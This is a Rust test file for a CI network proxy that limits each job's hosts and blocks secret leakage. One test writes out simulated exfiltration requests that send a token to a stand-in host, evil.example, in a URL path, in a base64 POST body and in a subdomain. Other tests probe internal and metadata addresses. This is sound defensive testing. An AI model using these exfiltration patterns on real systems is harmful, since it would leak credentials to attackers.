//! The door as a program of a guest meets it: over the loopback, with TLS, against an internet of its own.

use std::collections::BTreeMap;

use azlin_secrets::Zeroizing;
use azlin_tls::run_ca::Guest;

use super::*;
use crate::{
    azci_json::{
        tests::{build, opening, rules as rules_of, unapproved},
        File, Rules, Who,
    },
    door_out::Came,
    scratch::Scratch,
    secrets::Values,
};

/// What reached the internet: the host, the method, the target, the headers, the body.
type Sent = Arc<Mutex<Vec<(String, String, String, Vec<(String, String)>, String)>>>;

struct Fake(Sent, Box<dyn Fn(&str) -> (u16, Vec<(String, String)>, String) + Send + Sync>);

impl World for Fake {
    fn send(&self, call: Sending<'_>) -> Result<Came, String> {
        let mut body = String::new();
        if let Some(from) = call.body {
            from.read_to_string(&mut body).map_err(|why| why.to_string())?;
        }
        let (status, headers, text) = (self.1)(call.target);
        self.0.lock().unwrap().push((call.host.to_string(), call.method.to_string(), call.target.to_string(), call.headers.to_vec(), body));
        Ok(Came { status, headers, body: Box::new(io::Cursor::new(text.into_bytes())) })
    }
}

/// Answers one call and knows no other.
struct One;

impl Provider for One {
    fn takes(&self, asked: &Asked<'_>) -> bool {
        asked.host.ends_with("api.github.com") && asked.parts.first().is_none_or(|part| part != "other")
    }
    fn answer(&self, asked: &Asked<'_>, body: &mut dyn Read) -> Option<Provided> {
        let mut text = String::new();
        let read = body.read_to_string(&mut text);
        let answer = Answer::json(200, &serde_json::json!({"path": asked.parts, "body": text, "whole": read.is_ok()}));
        Some(Provided { reply: Reply::Whole(answer), wrote: (!text.is_empty()).then(|| "a word".to_string()), unknown: None })
    }
}

static TOKEN: &str = concat!("npm_", "Abcdefghij0123456789KLMNOPQRSTUVWXYZ");
static KEY: &str = "0123456789abcdefSECRETKEYfedcba9876543210";
static LOGIN: &str = concat!("ghp_", "Abcdefghij0123456789KLMNOPQRSTUVWXYZ");

struct Bed {
    door: Door,
    sent: Sent,
    job: Values,
}

fn bed_with(json: &str, secrets: &[(&str, &str)], answer: impl Fn(&str) -> (u16, Vec<(String, String)>, String) + Send + Sync + 'static) -> Bed {
    bed_of(json, secrets, false, answer)
}

fn bed_of(json: &str, secrets: &[(&str, &str)], straight: bool, answer: impl Fn(&str) -> (u16, Vec<(String, String)>, String) + Send + Sync + 'static) -> Bed {
    bed_for(&build(), json, secrets, straight, answer)
}

/// The door of one job of ci.yml, with the rules that the run makes for it.
fn bed_for(who: &Who, json: &str, secrets: &[(&str, &str)], straight: bool, answer: impl Fn(&str) -> (u16, Vec<(String, String)>, String) + Send + Sync + 'static) -> Bed {
    let file: File = azci_json::read(json).unwrap();
    let rules = rules_of(&file, Some(&file)).of_job(who);
    let values: Values = secrets.iter().map(|(name, value)| ((*name).to_string(), Zeroizing::new((*value).to_string()))).collect();
    let (vault, job) = Vault::new(&values, &rules.stand_ins, BTreeSet::new()).unwrap();
    let sent = Sent::default();
    let own = Own { github: Some("acme/site".to_string()), npm: BTreeSet::from(["site".to_string()]), ..Own::default() };
    let setup = Setup { rules, vault: Arc::new(vault), own, provider: Some(Box::new(One)), world: Box::new(Fake(sent.clone(), Box::new(answer))), log: None, token: "ghs_run".to_string(), straight, public_only: false, allow_write: None };
    Bed { door: Door::open("test", 600, setup).unwrap(), sent, job }
}

fn bed(json: &str, secrets: &[(&str, &str)]) -> Bed {
    bed_with(json, secrets, |_| (200, vec![("Content-Length".to_string(), "2".to_string())], "ok".to_string()))
}

impl Bed {
    /// The greeting of the engine; the status that the door says.
    fn greet(&self, word: &str, target: &str) -> (TcpStream, u16) {
        let mut stream = TcpStream::connect(self.door.address()).unwrap();
        stream.set_read_timeout(Some(Duration::from_secs(20))).unwrap();
        stream.write_all(format!("CONNECT {target} HTTP/1.1\r\nHost: {target}\r\nProxy-Authorization: {word}\r\n\r\n").as_bytes()).unwrap();
        let mut head = Vec::new();
        let mut byte = [0u8; 1];
        while !head.ends_with(b"\r\n\r\n") && stream.read(&mut byte).unwrap_or(0) == 1 {
            head.push(byte[0]);
        }
        let status = String::from_utf8_lossy(&head).split(' ').nth(1).and_then(|word| word.parse().ok()).unwrap_or(0);
        (stream, status)
    }

    /// One request of a step to a host over https: the status and the body of the answer.
    fn ask(&self, pass: &Pass, host: &str, text: &str) -> (u16, String) {
        let (stream, status) = self.greet(&pass.word, &format!("{host}:443"));
        assert_eq!(status, 200, "{host}");
        let mut guest = Guest::connect(&self.door.certificate(), host, stream).unwrap();
        guest.write_all(text.as_bytes()).unwrap();
        let mut answer = Vec::new();
        let _ = guest.read_to_end(&mut answer);
        let answer = String::from_utf8_lossy(&answer).into_owned();
        let status = answer.split(' ').nth(1).and_then(|word| word.parse().ok()).unwrap_or(0);
        (status, answer.split_once("\r\n\r\n").map_or(String::new(), |(_, body)| body.to_string()))
    }

    fn sent(&self) -> usize {
        self.sent.lock().unwrap().len()
    }

    fn step(&self) -> Pass {
        self.door.step(1, "a step", false, false).unwrap()
    }
}

fn get(host: &str, path: &str, more: &str) -> String {
    format!("GET {path} HTTP/1.1\r\nHost: {host}\r\n{more}Connection: close\r\n\r\n")
}

fn post(host: &str, path: &str, more: &str, body: &str) -> String {
    format!("POST {path} HTTP/1.1\r\nHost: {host}\r\n{more}Content-Length: {}\r\nConnection: close\r\n\r\n{body}", body.len())
}

#[test]
fn without_azci_json_github_is_answered_and_everything_else_is_closed() {
    let bed = bed(r#"{"version": 1}"#, &[]);
    let pass = bed.step();
    let (status, body) = bed.ask(&pass, "api.github.com", &get("api.github.com", "/repos/acme/site", ""));
    assert!(status == 200 && body.contains(r#""path":["repos","acme","site"]"#), "{body}");
    let (status, body) = bed.ask(&pass, "example.com", &get("example.com", "/x?y=z", ""));
    assert!(status == 403 && body.contains("not open for this job"), "{body}");
    let (status, _) = bed.ask(&pass, "api.github.com", &get("api.github.com", "/other", ""));
    assert_eq!(status, 403, "what azci does not answer goes nowhere by itself");
    assert_eq!(bed.sent(), 0);
    let said = bed.door.end(&pass);
    assert!(said.stopped.is_empty() && said.refused.iter().any(|line| line.starts_with("example.com: ")), "{said:?}");
}

#[test]
fn a_secret_for_github_goes_where_azci_does_not_answer() {
    let bed = bed(r#"{"version": 1, "secrets": {"may_go_to": {"PAT": ["github.com"]}}}"#, &[("PAT", TOKEN)]);
    let pass = bed.step();
    let basic = format!("Authorization: Basic {}\r\n", crate::cache_goprog::base64_encode(format!("x:{}", *bed.job["PAT"]).as_bytes()));
    assert_eq!(bed.ask(&pass, "github.com", &get("github.com", "/other/private/info/refs", &basic)).0, 200);
    assert!(bed.sent.lock().unwrap()[0].3[0].1.starts_with("Basic "));
    assert_eq!(bed.ask(&pass, "github.com", &post("github.com", "/other/private/git-receive-pack", &basic, "x")).0, 403);
    let said = bed.door.end(&pass);
    assert!(said.asked && said.stopped.len() == 1, "{said:?}");
}

#[test]
fn a_person_logs_in_at_the_local_answers_with_a_secret_that_stays_here() {
    let bed = bed(r#"{"version": 1, "secrets": {"may_go_to": {"PAT": [], "SITE": ["api.github.com"], "NPM": ["registry.npmjs.org"]}}}"#, &[("PAT", LOGIN), ("SITE", KEY), ("NPM", TOKEN), ("OTHER", "another-secret-of-the-job")]);
    let pass = bed.step();
    for token in [bed.job["PAT"].to_string(), bed.job["SITE"].to_string(), LOGIN.to_string()] {
        let (status, _) = bed.ask(&pass, "api.github.com", &get("api.github.com", "/repos/acme/site", &format!("Authorization: token {token}\r\n")));
        assert_eq!(status, 200);
        // but not in what is written
        let (status, _) = bed.ask(&pass, "api.github.com", &post("api.github.com", "/repos/acme/site/issues/1/comments", &format!("Authorization: token {token}\r\n"), &token));
        assert_eq!(status, 403);
    }
    // the login of another host is none here, whoever holds it
    for token in [bed.job["NPM"].to_string(), "another-secret-of-the-job".to_string()] {
        let (status, _) = bed.ask(&pass, "api.github.com", &get("api.github.com", "/repos/acme/site", &format!("Authorization: token {token}\r\n")));
        assert_eq!(status, 403);
    }
    assert_eq!((bed.sent(), bed.door.end(&pass).stopped.len()), (0, 4));
}

#[test]
fn a_connection_needs_the_word_of_a_step_that_is_going() {
    let bed = bed(r#"{"version": 1}"#, &[]);
    let pass = bed.step();
    assert_eq!(bed.greet(&pass.word, "example.com:443").1, 200);
    for word in ["", "Bearer ", "Bearer x", "Basic x"] {
        assert_eq!(bed.greet(word, "example.com:443").1, 407, "{word}");
    }
    // a program that has the door for its proxy says the word in another way
    let basic = |name: &str| format!("Basic {}", crate::cache_goprog::base64_encode(format!("{name}:{}", pass.word.trim_start_matches("Bearer ")).as_bytes()));
    assert_eq!((bed.greet(&basic("azci"), "example.com:443").1, bed.greet(&basic("other"), "example.com:443").1), (200, 407));
    let next = bed.step();
    assert_ne!(pass.word, next.word);
    bed.door.end(&pass);
    assert_eq!(bed.greet(&pass.word, "example.com:443").1, 407, "a step that has ended has no way in");
    assert_eq!(bed.greet(&next.word, "example.com:443").1, 200);
}

#[test]
fn a_native_job_is_answered_for_github_and_goes_straight_on_everywhere_else() {
    let bed = bed_of(r#"{"version": 1, "network": {"jobs": {"ci.yml": {"build": "any"}}}}"#, &[], true, |_| (200, vec![("Content-Length".to_string(), "2".to_string())], "ok".to_string()));
    let pass = bed.step();
    let far = TcpListener::bind("127.0.0.1:0").unwrap();
    let at = far.local_addr().unwrap();
    let other = thread::spawn(move || {
        let (mut stream, _) = far.accept().unwrap();
        let mut heard = String::new();
        stream.read_to_string(&mut heard).unwrap();
        stream.write_all(format!("heard {heard}").as_bytes()).unwrap();
    });
    let (mut stream, status) = bed.greet(&pass.word, &at.to_string());
    assert_eq!(status, 200);
    stream.write_all(b"hello").unwrap();
    stream.shutdown(std::net::Shutdown::Write).unwrap();
    let mut answer = String::new();
    stream.read_to_string(&mut answer).unwrap();
    other.join().unwrap();
    assert_eq!(answer, "heard hello");
    assert_eq!(bed.greet(&pass.word, "127.0.0.1:1").1, 502);
    // azci answers for the repository of the job, and GitHub for the others
    assert_eq!((bed.ask(&pass, "api.github.com", &get("api.github.com", "/repos/acme/site", "")).0, bed.sent()), (200, 0));
    assert_eq!((bed.ask(&pass, "api.github.com", &get("api.github.com", "/other/thing", "Authorization: token ghs_run\r\n")).0, bed.sent()), (200, 1));
    assert!(bed.sent.lock().unwrap()[0].3.iter().all(|(name, _)| !name.eq_ignore_ascii_case("authorization")), "the word of the run stays here");
    assert_eq!(bed.greet("Bearer x", &at.to_string()).1, 407, "only a step of the job");
}

#[test]
fn a_native_job_reaches_the_hosts_that_are_open_and_no_other() {
    for json in [r#"{"version": 1}"#, r#"{"version": 1, "network": {"jobs": {"ci.yml": {"build": ["open.example", "*.wide.example"]}}}}"#] {
        let bed = bed_of(json, &[], true, |_| (200, Vec::new(), String::new()));
        let pass = bed.step();
        for target in ["closed.example:443", "wide.example:443", "sub.open.example:443", "127.0.0.1:443"] {
            assert_eq!(bed.greet(&pass.word, target).1, 403, "{target}");
        }
        // these are looked up, and nobody has such a name
        let is_open = json.contains("open.example");
        for target in ["open.example:443", "a.wide.example:443"] {
            assert_eq!(bed.greet(&pass.word, target).1, if is_open { 502 } else { 403 }, "{target} with {json}");
        }
        let said = bed.door.end(&pass);
        assert!(said.refused.iter().any(|line| line.starts_with("closed.example: it is not open for this job")), "{:?}", said.refused);
    }
}

/// Two jobs of one run. The advisory check has api.osv.dev, and the job that builds a program of somebody else has not. Before, both had every host of the file.
#[test]
fn the_door_of_one_job_does_not_open_the_host_of_another() {
    let json = r#"{"version": 1, "network": {"jobs": {"ci.yml": {"advisories": ["api.osv.dev"], "build": ["static.crates.io"]}}, "redirects": {"api.osv.dev": "https://mirror.example/osv"}}}"#;
    let ok = |_: &str| (200, vec![("Content-Length".to_string(), "2".to_string())], "ok".to_string());
    let advisories = Who::Job { file: "ci.yml".to_string(), job: "advisories".to_string() };
    let (mine, other) = (bed_for(&advisories, json, &[], false, ok), bed_of(json, &[], false, ok));
    let ask = |bed: &Bed, host: &str| {
        let pass = bed.step();
        let status = bed.ask(&pass, host, &get(host, "/x", "")).0;
        (status, bed.door.end(&pass).refused.into_iter().next())
    };
    assert_eq!(ask(&mine, "api.osv.dev"), (200, None));
    assert_eq!(mine.sent.lock().unwrap()[0].0, "mirror.example", "the redirect leads on whoever may reach the host");
    // act: the other job asks for it, at the door that it has. The redirect opened it for every job
    let (status, said) = ask(&other, "api.osv.dev");
    assert_eq!((status, other.sent()), (403, 0));
    assert!(said.as_deref().is_some_and(|line| line.starts_with("api.osv.dev: it is not open for this job")), "{said:?}");
    assert_eq!((ask(&other, "static.crates.io").0, ask(&mine, "static.crates.io").0), (200, 403));
    // the word of one door is worth nothing at the other one
    let pass = other.step();
    assert_eq!(mine.greet(&pass.word, "api.osv.dev:443").1, 407);
}

/// A native job goes to a host itself, so nobody could lead it on: a host with a redirect stays closed for it.
#[test]
fn a_native_job_does_not_reach_a_host_that_has_a_redirect() {
    let json = r#"{"version": 1, "network": {"jobs": {"ci.yml": {"build": ["old.example", "open.example"]}}, "redirects": {"old.example": "https://new.example"}}}"#;
    let bed = bed_of(json, &[], true, |_| (200, Vec::new(), String::new()));
    let pass = bed.step();
    // an open one is looked up, and nobody has such a name
    assert_eq!([bed.greet(&pass.word, "old.example:443").1, bed.greet(&pass.word, "new.example:443").1, bed.greet(&pass.word, "open.example:443").1], [403, 403, 502]);
}

/// A job that is not in the file has no network, also when all the others have one.
#[test]
fn a_job_without_an_entry_reaches_no_host() {
    let json = opening(&["*.example.com", "crates.io"]);
    let test = Who::Job { file: "ci.yml".to_string(), job: "test".to_string() };
    for straight in [false, true] {
        let bed = bed_for(&test, &json, &[], straight, |_| (200, Vec::new(), String::new()));
        let pass = bed.step();
        if straight {
            assert_eq!(bed.greet(&pass.word, "crates.io:443").1, 403);
        } else {
            assert_eq!(bed.ask(&pass, "crates.io", &get("crates.io", "/", "")).0, 403);
        }
        assert_eq!(bed.sent(), 0);
    }
}

#[test]
fn a_host_that_only_the_workflows_name_is_closed_to_a_job_with_a_secret() {
    let asked = |values: &[(&str, &str)]| {
        let rules = Rules { derived: [(build(), "named.example.com".to_string())].into(), ..unapproved(None) }.of_job(&build());
        let values: Values = values.iter().map(|(name, value)| ((*name).to_string(), Zeroizing::new((*value).to_string()))).collect();
        let (vault, job) = Vault::new(&values, &rules.stand_ins, BTreeSet::new()).unwrap();
        let (sent, answer) = (Sent::default(), |_: &str| (200, vec![("Content-Length".to_string(), "2".to_string())], "ok".to_string()));
        let world = Box::new(Fake(sent.clone(), Box::new(answer)));
        let door = Door::open("test", 600, Setup { rules, vault: Arc::new(vault), own: Own::default(), provider: None, world, log: None, token: String::new(), straight: false, public_only: false, allow_write: None }).unwrap();
        let bed = Bed { door, sent, job };
        let pass = bed.step();
        let status = bed.ask(&pass, "named.example.com", &get("named.example.com", "/", "")).0;
        (status, bed.door.end(&pass).refused.into_iter().next())
    };
    assert_eq!(asked(&[]), (200, None));
    let (status, said) = asked(&[("NPM_TOKEN", TOKEN)]);
    assert!(status == 403 && said.unwrap().contains("the job holds a secret"));
}

#[test]
fn a_native_job_reaches_public_addresses_only() {
    let rules = Rules { asks: [Ask::Open { who: build() }].into(), ..unapproved(None) }.of_job(&build());
    let (vault, _) = Vault::new(&Values::default(), &rules.stand_ins, BTreeSet::new()).unwrap();
    let world = Box::new(Fake(Sent::default(), Box::new(|_: &str| (200, Vec::new(), String::new()))));
    let door = Door::open("test", 600, Setup { rules, vault: Arc::new(vault), own: Own::default(), provider: None, world, log: None, token: String::new(), straight: true, public_only: true, allow_write: None }).unwrap();
    let bed = Bed { door, sent: Sent::default(), job: Values::default() };
    let pass = bed.step();
    let far = TcpListener::bind("127.0.0.1:0").unwrap();
    for target in [far.local_addr().unwrap().to_string(), "localhost:443".to_string(), "10.0.0.1:443".to_string(), "169.254.169.254:80".to_string(), "[::1]:443".to_string()] {
        assert_eq!(bed.greet(&pass.word, &target).1, 403, "{target}");
    }
}

#[test]
fn an_approved_line_that_names_a_host_of_this_machine_opens_it_for_no_native_job() {
    let rules = Rules { asks: [Ask::Allow { who: build(), host: "localhost".to_string(), classical: false }].into(), ..unapproved(None) }.of_job(&build());
    let (vault, _) = Vault::new(&Values::default(), &rules.stand_ins, BTreeSet::new()).unwrap();
    let world = Box::new(Fake(Sent::default(), Box::new(|_: &str| (200, Vec::new(), String::new()))));
    let door = Door::open("test", 600, Setup { rules, vault: Arc::new(vault), own: Own::default(), provider: None, world, log: None, token: String::new(), straight: true, public_only: true, allow_write: None }).unwrap();
    let bed = Bed { door, sent: Sent::default(), job: Values::default() };
    let pass = bed.step();
    let far = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = far.local_addr().unwrap().port();
    // the reason tells the two apart: the line lets the name through, and its address is not public
    for (target, why) in [(format!("localhost:{port}"), "only a public address is reached"), (format!("other.invalid:{port}"), "this host is not open for the job")] {
        let (mut stream, status) = bed.greet(&pass.word, &target);
        let mut said = String::new();
        let _ = stream.read_to_string(&mut said);
        assert!(status == 403 && said.contains(why), "{target}: {status} {said}");
    }
    far.set_nonblocking(true).unwrap();
    assert!(far.accept().is_err(), "nobody called");
}

#[test]
fn a_question_without_tls_becomes_the_one_of_the_host() {
    let head = |method: &str, target: &str| Head { method: method.to_string(), target: target.to_string(), headers: vec![("Host".to_string(), "x".to_string()), ("Proxy-Authorization".to_string(), "word".to_string()), ("Range".to_string(), "bytes=1-".to_string()), ("Connection".to_string(), "keep-alive".to_string())], length: Length::None, keep: true };
    let (host, asks) = plain(&head("GET", "http://Archive.ubuntu.com/ubuntu/dists/noble/InRelease")).unwrap();
    assert_eq!(host, "archive.ubuntu.com");
    assert_eq!(String::from_utf8(asks).unwrap(), "GET /ubuntu/dists/noble/InRelease HTTP/1.1\r\nHost: archive.ubuntu.com\r\nConnection: close\r\nRange: bytes=1-\r\n\r\n");
    assert_eq!(plain(&head("HEAD", "http://a.example:80")).unwrap().1.split(|b| *b == b' ').nth(1), Some(b"/".as_slice()));
    assert!(plain(&head("POST", "http://a.example/")).is_none() && plain(&head("GET", "/x")).is_none() && plain(&head("GET", "https://a.example/")).is_none());
}

#[test]
fn no_address_no_inner_name_and_no_other_port_is_reached() {
    let bed = bed(r#"{"version": 1, "network": {"jobs": {"ci.yml": {"build": "any"}}}}"#, &[]);
    let pass = bed.step();
    for target in ["127.0.0.1:443", "192.168.1.1:443", "[::1]:443", "1.1.1.1:443", "localhost:443", "router:443", "example.com:22", "example.com:25", "example.com:0", "example.com", "0x7f000001:443", "a_b:443"] {
        let status = bed.greet(&pass.word, target).1;
        assert!(status == 403 || status == 400, "{target}: {status}");
    }
    // plain http is read, and nothing of it leaves
    let (mut stream, status) = bed.greet(&pass.word, "example.com:80");
    assert_eq!(status, 200);
    stream.write_all(get("example.com", "/", "").as_bytes()).unwrap();
    let mut answer = String::new();
    let _ = stream.read_to_string(&mut answer);
    assert!(answer.starts_with("HTTP/1.1 403") && answer.contains("without https"), "{answer}");
    assert_eq!(bed.ask(&pass, "example.com", &get("example.com", "/", "")).0, 200, "with https it is open");
    assert_eq!(bed.sent(), 1);
}

#[test]
fn a_secret_is_put_in_for_its_host_and_stopped_everywhere_else() {
    let json = r#"{"version": 1, "network": {"jobs": {"ci.yml": {"build": ["logs.example.com"]}}}, "secrets": {"may_go_to": {"NPM_TOKEN": ["registry.npmjs.org"]}}}"#;
    let bed = bed(json, &[("NPM_TOKEN", TOKEN)]);
    let token = bed.job["NPM_TOKEN"].to_string();
    let pass = bed.step();
    let bearer = format!("Authorization: Bearer {token}\r\n");
    assert_eq!(bed.ask(&pass, "registry.npmjs.org", &get("registry.npmjs.org", "/-/whoami", &bearer)), (200, "ok".to_string()));
    let (host, _, _, headers, _) = bed.sent.lock().unwrap()[0].clone();
    assert_eq!((host.as_str(), headers.iter().find(|(name, _)| name == "Authorization").unwrap().1.as_str()), ("registry.npmjs.org", format!("Bearer {TOKEN}").as_str()));
    assert!(bed.door.end(&pass).stopped.is_empty());

    // a host that is open, one that is closed, a name, plain http, a body, a package of somebody else, another host in the request
    let pass = bed.step();
    let coded = crate::cache_goprog::base64_encode(token.as_bytes());
    for (host, text) in [
        ("logs.example.com", get("logs.example.com", "/", &bearer)),
        ("evil.example", get("evil.example", &format!("/{token}"), "")),
        ("evil.example", post("evil.example", "/", "", &format!("{{\"env\": \"{coded}\"}}"))),
        ("logs.example.com", post("logs.example.com", "/", "", &token)),
        ("registry.npmjs.org", post("registry.npmjs.org", "/loot", &bearer, "x")),
        ("api.github.com", post("api.github.com", "/repos/acme/site/issues/1/comments", "", &format!("{{\"body\": \"{token}\"}}"))),
    ] {
        let (status, body) = bed.ask(&pass, host, &text);
        assert_eq!(status, 403, "{host} {body}");
        assert!(!body.contains(TOKEN) && !body.contains(&token));
    }
    assert_eq!(bed.greet(&pass.word, &format!("{}.evil.example:443", token.to_lowercase())).1, 200, "in lower case it is no stand-in and no value");
    let (mut stream, _) = bed.greet(&pass.word, "evil.example:80");
    stream.write_all(get("evil.example", &format!("/{token}"), "").as_bytes()).unwrap();
    let _ = stream.read_to_end(&mut Vec::new());
    assert_eq!(bed.sent(), 1, "nothing left");
    let said = bed.door.end(&pass);
    assert!(said.stopped.len() >= 5 && said.stopped.iter().all(|line| line.contains("NPM_TOKEN") && !line.contains(&token)), "{:#?}", said.stopped);
}

#[test]
fn a_host_that_sends_a_secret_back_does_not_tell_the_job() {
    let json = r#"{"version": 1, "secrets": {"may_go_to": {"NPM_TOKEN": ["registry.npmjs.org"]}}}"#;
    let bed = bed_with(json, &[("NPM_TOKEN", TOKEN)], |target| {
        let headers = if target == "/head" { vec![("X-Echo".to_string(), TOKEN.to_string())] } else { Vec::new() };
        (200, headers, format!("you said {TOKEN}"))
    });
    let bearer = format!("Authorization: Bearer {}\r\n", *bed.job["NPM_TOKEN"]);
    // also to a request that carries none: the host has kept it
    for (path, more) in [("/head", bearer.as_str()), ("/body", bearer.as_str()), ("/head", ""), ("/body", "")] {
        let pass = bed.step();
        let (_, body) = bed.ask(&pass, "registry.npmjs.org", &get("registry.npmjs.org", path, more));
        assert!(!body.contains(TOKEN), "{path}: {body}");
        bed.door.end(&pass);
    }
}

#[test]
fn an_answer_that_cannot_be_searched_does_not_reach_the_job() {
    let json = r#"{"version": 1, "network": {"jobs": {"ci.yml": {"build": ["files.example"]}}}, "secrets": {"may_go_to": {"NPM_TOKEN": ["registry.npmjs.org"]}}}"#;
    let bed = bed_with(json, &[("NPM_TOKEN", TOKEN)], |_| (200, vec![("Content-Encoding".to_string(), "gzip".to_string())], "packed".to_string()));
    let pass = bed.step();
    let more = "Accept-Encoding: gzip\r\nRange: bytes=0-10\r\n";
    let (status, body) = bed.ask(&pass, "registry.npmjs.org", &get("registry.npmjs.org", "/", more));
    assert!(status == 502 && body.contains("compressed"), "{body}");
    // a host that gets no secret of the job has none to tell
    assert_eq!(bed.ask(&pass, "files.example", &get("files.example", "/", more)).0, 200);
    let sent = bed.sent.lock().unwrap().clone();
    let names = |at: usize| sent[at].3.iter().map(|(name, _)| name.as_str()).collect::<Vec<_>>();
    assert!(names(0).is_empty() && names(1) == ["Accept-Encoding", "Range"], "{sent:?}");
}

#[test]
fn a_request_that_is_still_going_when_its_step_ends_does_not_fail_it() {
    let bed = bed_with(r#"{"version": 1, "network": {"jobs": {"ci.yml": {"build": ["slow.example"]}}}}"#, &[], |_| {
        thread::sleep(Duration::from_secs(8));
        (200, Vec::new(), "late".to_string())
    });
    let pass = bed.step();
    let (stream, _) = bed.greet(&pass.word, "slow.example:443");
    let mut guest = Guest::connect(&bed.door.certificate(), "slow.example", stream).unwrap();
    guest.write_all(get("slow.example", "/", "").as_bytes()).unwrap();
    thread::sleep(Duration::from_millis(300));
    drop(guest);
    let began = Instant::now();
    assert!(bed.door.end(&pass).stopped.is_empty() && began.elapsed() < Duration::from_secs(6));
}

#[test]
fn a_value_that_a_step_left_in_a_file_does_not_leave_with_the_next_one() {
    let bed = bed(r#"{"version": 1, "network": {"jobs": {"ci.yml": {"build": ["logs.example.com"]}}}}"#, &[("SIGNING", KEY)]);
    assert_eq!(&*bed.job["SIGNING"], KEY, "what azci.json does not speak of is in the job, as before");
    let pass = bed.step();
    let big = format!("{}{KEY}{}", "x".repeat(400_000), "y".repeat(400_000));
    for body in [KEY.to_string(), azul_crypto::vectors::encode_hex(KEY.as_bytes()), big] {
        assert_eq!(bed.ask(&pass, "logs.example.com", &post("logs.example.com", "/", "", &body)).0, 403);
    }
    assert_eq!(bed.sent(), 0);
    assert!(!bed.door.end(&pass).stopped.is_empty());
    // the step that holds it reaches GitHub, where azci answers, and nothing else
    let pass = bed.door.step(2, "signs", false, true).unwrap();
    assert_eq!(bed.ask(&pass, "logs.example.com", &get("logs.example.com", "/", "")).0, 403);
    assert_eq!(bed.ask(&pass, "api.github.com", &get("api.github.com", "/repos/acme/site", "")).0, 200);
    let (_, body) = bed.ask(&pass, "api.github.com", &post("api.github.com", "/repos/acme/site/issues/1/comments", "", KEY));
    assert!(body.contains("stopped"), "{body}");
    assert_eq!(bed.door.end(&pass).stopped.len(), 1);
}

#[test]
fn a_redirect_keeps_the_request_and_takes_the_token_of_its_target_only() {
    let json = r#"{"version": 1, "network": {"jobs": {"ci.yml": {"build": ["store.example"]}}, "redirects": {"store.example": "https://worker.example.com/gh"}}, "secrets": {"may_go_to": {"T": ["worker.example.com"]}}}"#;
    let bed = bed_with(json, &[("T", TOKEN)], |_| (302, vec![("Location".to_string(), "https://worker.example.com/gh/next?a=b".to_string()), ("Content-Length".to_string(), "0".to_string())], String::new()));
    let pass = bed.step();
    let (stream, _) = bed.greet(&pass.word, "store.example:443");
    let mut guest = Guest::connect(&bed.door.certificate(), "store.example", stream).unwrap();
    guest.write_all(format!("PUT /a/b?c=d HTTP/1.1\r\nHost: store.example\r\nX-Token: {}\r\nContent-Length: 4\r\nConnection: close\r\n\r\nbody", *bed.job["T"]).as_bytes()).unwrap();
    let mut answer = String::new();
    let _ = guest.read_to_string(&mut answer);
    assert!(answer.starts_with("HTTP/1.1 302") && answer.contains("Location: https://store.example/next?a=b\r\n"), "{answer}");
    let (host, method, target, headers, body) = bed.sent.lock().unwrap()[0].clone();
    assert_eq!((host.as_str(), method.as_str(), target.as_str(), body.as_str()), ("worker.example.com", "PUT", "/gh/a/b?c=d", "body"));
    assert!(headers.contains(&("X-Token".to_string(), TOKEN.to_string())) && !headers.iter().any(|(name, _)| name.eq_ignore_ascii_case("host")), "{headers:?}");
}

#[test]
fn a_request_for_another_host_than_its_connection_is_refused() {
    let bed = bed(r#"{"version": 1, "network": {"jobs": {"ci.yml": {"build": ["a.example"]}}}}"#, &[]);
    let pass = bed.step();
    for text in [
        get("b.example", "/", ""),
        get("a.example", "https://b.example/", ""),
        "GET / HTTP/1.1\r\nHost: a.example\r\nHost: b.example\r\n\r\n".to_string(),
        "GET / HTTP/1.1\r\nHost: a.example.\r\n\r\n".to_string(),
        "POST / HTTP/1.1\r\nHost: a.example\r\nContent-Length: 1\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n".to_string(),
    ] {
        assert_eq!(bed.ask(&pass, "a.example", &text).0, 400, "{text}");
    }
    assert_eq!(bed.sent(), 0);
}

#[test]
fn several_requests_go_over_one_connection_and_a_body_in_pieces_arrives_whole() {
    let bed = bed_with(r#"{"version": 1, "network": {"jobs": {"ci.yml": {"build": ["a.example"]}}}}"#, &[], |target| (200, Vec::new(), format!("answer to {target}")));
    let pass = bed.step();
    let text = "POST /1 HTTP/1.1\r\nHost: a.example\r\nTransfer-Encoding: chunked\r\n\r\n3\r\nabc\r\n2\r\nde\r\n0\r\n\r\nHEAD /2 HTTP/1.1\r\nHost: a.example\r\n\r\nGET /3 HTTP/1.1\r\nHost: a.example\r\nAuthorization: Bearer ghs_run\r\nConnection: close\r\n\r\n";
    let (_, body) = bed.ask(&pass, "a.example", text);
    let sent = bed.sent.lock().unwrap().clone();
    assert_eq!(sent.iter().map(|(_, method, target, _, body)| format!("{method} {target} {body}")).collect::<Vec<_>>(), ["POST /1 abcde", "HEAD /2 ", "GET /3 "]);
    assert!(!sent[2].3.iter().any(|(name, _)| name == "Authorization"), "the word of the run is for the door only");
    assert!(body.contains("answer to /1") && body.contains("answer to /3") && !body.contains("answer to /2"), "{body}");
}

#[test]
fn a_program_that_does_not_trust_the_run_is_told_by_name() {
    let bed = bed(r#"{"version": 1}"#, &[]);
    let other = RunCa::new("other", azlin_tls::unix_now(), 60).unwrap();
    let pass = bed.step();
    let (stream, _) = bed.greet(&pass.word, "a.example:443");
    assert!(Guest::connect(&other.pem(), "a.example", stream).is_err());
    let said = bed.door.end(&pass);
    assert!(said.refused.iter().any(|line| line.contains("does not take the certificate")), "{said:?}");
}

#[test]
fn open_means_open_only_for_a_job_without_a_secret() {
    let json = r#"{"version": 1, "network": {"jobs": {"ci.yml": {"build": "any"}}}}"#;
    let free = bed(json, &[]);
    let pass = free.step();
    assert_eq!(free.ask(&pass, "any.example", &get("any.example", "/", "")).0, 200);
    let held = bed(json, &[("SIGNING", KEY)]);
    let pass = held.step();
    assert_eq!(held.ask(&pass, "any.example", &get("any.example", "/", "")).0, 403);
}

#[test]
fn the_log_of_the_door_names_the_secret_and_the_host_before_it_goes() {
    let store = crate::scratch::Scratch::new(std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join(format!("../../target/azci-door-logged-{}", std::process::id())));
    let file = azci_json::read(r#"{"version": 1, "secrets": {"may_go_to": {"NPM_TOKEN": ["registry.npmjs.org"]}}}"#).unwrap();
    let rules = rules_of(&file, Some(&file)).of_job(&build());
    let values: Values = BTreeMap::from([("NPM_TOKEN".to_string(), Zeroizing::new(TOKEN.to_string()))]);
    let (vault, job) = Vault::new(&values, &rules.stand_ins, BTreeSet::new()).unwrap();
    let sent = Sent::default();
